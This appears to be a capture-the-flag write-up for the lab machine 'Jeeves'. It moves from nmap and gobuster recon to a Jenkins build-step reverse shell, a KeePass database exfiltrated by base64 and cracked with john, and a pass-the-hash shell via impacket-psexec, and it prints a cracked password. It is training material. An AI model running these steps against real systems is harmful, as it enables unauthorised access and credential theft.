---
publish: true
title: Jeeves
created: 2026-12-03T01:47:44.988Z
modified: 2026-12-31T05:15:59.638Z
---

![](<attachments/Pasted image 20261231001419.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.91.48
```

Nmap result:
```
PORT      STATE SERVICE      VERSION  
80/tcp    open  http         Microsoft IIS httpd 10.0  
|_http-title: Ask Jeeves  
|_http-server-header: Microsoft-IIS/10.0  
| http-methods:    
|_  Potentially risky methods: TRACE  
135/tcp   open  msrpc        Microsoft Windows RPC  
445/tcp   open  microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)  
50000/tcp open  http         Jetty 9.4.z-SNAPSHOT  
|_http-title: Error 404 Not Found  
|_http-server-header: Jetty(9.4.z-SNAPSHOT)  
Service Info: Host: JEEVES; OS: Windows; CPE: cpe:/o:microsoft:windows  
  
Host script results:  
|_clock-skew: mean: 4h59m23s, deviation: 0s, median: 4h59m23s  
| smb2-security-mode:    
|   3.1.1:    
|_    Message signing enabled but not required  
| smb-security-mode:    
|   account_used: guest  
|   authentication_level: user  
|   challenge_response: supported  
|_  message_signing: disabled (dangerous, but default)  
| smb2-time:    
|   date: 2026-12-03T06:15:21  
|_  start_date: 2026-12-03T06:05:27
```


It appears there is a web server on port 50000. There is no apparent redirect/landing page that it automatically sends me to when browsing to the address.

We will use gobuster to brute force for the next directory

```
gobuster dir -u http://10.129.91.48:50000 -wordlist /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

We come across the directory "askjeeves"

We do some further discovery, adding the extra directories in the background just to find any extra folders that may be useful in the future

Whenever your browse to this, it redirects us to Jenkins. It appears no login is required. We see that it is running on Jenkins 2.87

![Pasted image 20261202234726](<attachments/Pasted image 20261202234726.png>)

Browsing through here, it appears we can setup a new job, and choose the Freestyle project.
![Pasted image 20261203000546](<attachments/Pasted image 20261203000546.png>)

Scrolling down on the next page, we can see that there is a "Build Step" that allows a dropdown for running commands. We can abuse something of this nature for a reverse shell. 

![Pasted image 20261203000626](<attachments/Pasted image 20261203000626.png>)

After choosing the Windows batch command option, I setup a simple PowerShell payload. 

I applied the changes and saved the build step. I executed the payload with the "Build Now" option

![Pasted image 20261203000841](<attachments/Pasted image 20261203000841.png>)

This allowed me to catch the reverse shell using Penelope on my end. 
![Pasted image 20261203000932](<attachments/Pasted image 20261203000932.png>)

We have caught a session on the device under the user "kohsuke" which allows us to get our first flag 

![Pasted image 20261203001409](<attachments/Pasted image 20261203001409.png>)

When enumerating the Host, we discovered a keepass file in the documents directory. I had issues with the native download feature on Penelope, so I encoded the file into base 64, copied to my machine, and decoded it. 

```
[Convert]::ToBase64String((Get-Content -path "C:\Users\kohsuke\Documents\CEH.kdbx" -Encoding byte))
```

![Pasted image 20261203181950](<attachments/Pasted image 20261203181950.png>)

then on my attack host, 
```
echo A9mimmf7S7UBAAMAAh...<snip> | base64 -d > CEH.kdbx
```

We can now use John to extract the hash, since it will be password protected.

```
keepass2john CEH.kdbx > keepass_hash
```

We then attempt to crack the hash. 

```
john keepass_hash --wordlist=../../../../rockyou.txt
```

This was successful. We retrieve the password "moonshine1"
![Pasted image 20261203182447](<attachments/Pasted image 20261203182447.png>)

We come across a series of passwords in the file. Most notably, my first instinct is to checkout this hash for "backup stuff"
![](<attachments/Pasted image 20261204234234.png>)

This allowed us to gain a shell with impacket-psexec using Pass the Hash.
```
impacket-psexec Administrator@10.129.91.48 -hashes aad3b435b51404eeaad3b435b51404ee:<snip>
```

![](<attachments/Pasted image 20261204235842.png>)

on the Administrators desktop we see a file 'hm.txt' where we would expect the flag. After using various flags with the dir command, we find an interesting instance of the file running in an alternate data stream

![Pasted image 20261203191945](<attachments/Pasted image 20261203191945.png>)

Viewing the contents allows us to get the final flag!

![Pasted image 20261203192031](<attachments/Pasted image 20261203192031.png>)
